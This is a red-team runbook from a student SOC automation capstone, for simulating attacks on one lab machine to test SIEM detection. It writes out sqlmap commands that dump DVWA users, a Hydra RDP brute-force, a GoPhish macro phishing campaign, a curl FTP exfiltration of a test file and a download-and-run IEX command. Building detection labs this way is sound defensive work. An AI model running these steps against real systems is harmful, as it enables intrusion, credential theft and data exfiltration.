# Run This — Single-Machine Attack Simulation Runbook

**Author:** Member 5 — Attack Simulation Engineer (Red Team)
**Project:** AI-Assisted SOC Automation Capstone

---

## 0. What this replaces

The original plan used 3 separate VMs (Kali, Windows, Ubuntu/DVWA). This runbook collapses that into
**one Windows machine** (your real PC, or the Windows VM you already built for the SIEM side), using
**PowerShell** for everything except Hydra, which runs inside **WSL** (Windows Subsystem for Linux) on
that same machine. Fewer moving parts, same attack logic, same log fields, same rules exercised.

If you still want the full 3-VM version instead, use `../Lab_Build_Guide.md` and
`../week2/Tested_Attack_Stages.md` — this file is the fast-path alternative.

## 1. One-Time Setup

### 1.1 Enable WSL (for Hydra only)
In an **Administrator PowerShell**:
```powershell
wsl --install
```
Restart if prompted, then open the Ubuntu shell it installs and run:
```bash
sudo apt update && sudo apt install -y hydra
```

### 1.2 Install Nmap for Windows
Download and install from https://nmap.org/download.html (check "Register Npcap" during setup).
Verify in PowerShell:
```powershell
nmap --version
```

### 1.3 Install Python + sqlmap
```powershell
winget install Python.Python.3.12
python -m pip install --upgrade pip
git clone https://github.com/sqlmapproject/sqlmap.git C:\tools\sqlmap
```

### 1.4 Install Atomic Red Team
```powershell
IEX (IWR 'https://raw.githubusercontent.com/redcanaryco/invoke-atomicredteam/master/install-atomicredteam.ps1' -UseBasicParsing)
Install-AtomicRedTeam -getAtomics -Force
```

### 1.5 Install GoPhish
Download the Windows release from https://github.com/gophish/gophish/releases, unzip to
`C:\tools\gophish`, then:
```powershell
cd C:\tools\gophish
.\gophish.exe
```
Log in at `https://127.0.0.1:3333`.

### 1.6 Target: DVWA
If you don't have the Ubuntu/DVWA VM, run DVWA locally via Docker Desktop for Windows instead:
```powershell
docker run -d -p 80:80 --name dvwa vulnerables/web-dvwa
```
Browse to `http://localhost/setup.php` → Create/Reset Database. Set DVWA Security to **low**.

### 1.7 Confirm Sysmon + Winlogbeat are already running
These should already be installed per the SIEM engineer's setup (Member 1). Confirm in Event Viewer
under **Applications and Services Logs → Microsoft → Windows → Sysmon → Operational** that events are
being recorded, and that Winlogbeat is shipping to Kibana (check Discover for `winlogbeat-*`).

### 1.8 Create the disposable brute-force target account
In an Administrator PowerShell:
```powershell
net user soc-test Pa$$w0rd123 /add
```
This is the account Hydra will attack — change the password to whatever weak value you want to test.

### 1.9 Enable RDP (if testing brute force over RDP)
```powershell
Set-ItemProperty -Path 'HKLM:\System\CurrentControlSet\Control\Terminal Server' -Name "fDenyTSConnections" -Value 0
Enable-NetFirewallRule -DisplayGroup "Remote Desktop"
```

---

## 2. Run Every Stage

Run these **in order**. Replace `TARGET_IP` with `localhost`/`127.0.0.1` if DVWA is on the same
machine, or with the real IP if DVWA is still on a separate VM.

### Stage 1 — Reconnaissance (PowerShell)
```powershell
nmap -sV -O TARGET_IP -oN C:\tools\stage1_recon.txt
Get-Content C:\tools\stage1_recon.txt
```

### Stage 2 — Web Attack / SQL Injection (PowerShell)
```powershell
cd C:\tools\sqlmap
python sqlmap.py -u "http://TARGET_IP/vulnerabilities/sqli/?id=1&Submit=Submit#" `
  --cookie="PHPSESSID=<paste_your_session_cookie>; security=low" `
  --batch --dbs

python sqlmap.py -u "http://TARGET_IP/vulnerabilities/sqli/?id=1&Submit=Submit#" `
  --cookie="PHPSESSID=<paste_your_session_cookie>; security=low" `
  --batch -D dvwa -T users --dump
```
> Get the `PHPSESSID` cookie value from your browser's dev tools (F12 → Application → Cookies) after
> logging into DVWA once.

### Stage 3 — Brute Force (inside WSL, attacking Windows RDP)
Open the **Ubuntu (WSL)** shell:
```bash
hydra -l soc-test -P /usr/share/wordlists/rockyou-sample.txt rdp://TARGET_IP
```
> If `rockyou-sample.txt` doesn't exist, make a small one:
> `printf "111111\npassword1\nqwerty\nPa$$w0rd123\n" > wordlist.txt` then use `-P wordlist.txt`.

### Stage 4 — Phishing (GoPhish, PowerShell + browser)
1. In the GoPhish admin UI (`https://127.0.0.1:3333`), create a campaign targeting a test mailbox on
   this machine.
2. Attach `macro_test.docm` (a Word doc with a macro that runs `powershell.exe -Command "Write-Host test"`).
3. Open the email and enable macros, confirm `powershell.exe` launches.

### Stage 5 — Execution (PowerShell, as Administrator)
```powershell
Invoke-AtomicTest T1204.002 -TestNumbers 1
```

### Stage 6 — Exfiltration (PowerShell)
```powershell
fsutil file createnew C:\tools\test_payload_60mb.bin 60000000
curl.exe -T C:\tools\test_payload_60mb.bin ftp://<destination_IP>/incoming/
```
> If you don't have an FTP destination, use a simple netcat-style transfer instead via WSL on both ends,
> or just measure the file write/read as a stand-in and note that in your log.

---

## 3. After Each Stage — What To Capture

For every stage above:
1. Screenshot (or export) the matching event in **Kibana → Discover**.
2. Screenshot the **Kibana → Alerts** page if a rule fired.
3. Screenshot or export **n8n's execution log** if the alert reached a playbook.
4. Paste the raw PowerShell/WSL terminal output into `../week4/Attack_Log_Final.md` replacing the
   placeholder rows.

## 4. Send These Back

Once you've run what you can, send:
- The terminal output text (copy/paste is fine, screenshots also fine)
- Kibana screenshots/exports for each stage
- n8n execution log screenshot/export
- Anything that *didn't* work as expected — that's useful too, not a failure

With that, the final attack log and Chapter 6 get updated from real single-machine results instead of
placeholders.

---
*This is the fast-path, single-machine version of the attack simulation. Functionally equivalent to the
3-VM plan in `../Lab_Build_Guide.md`, just fewer VMs to manage.*
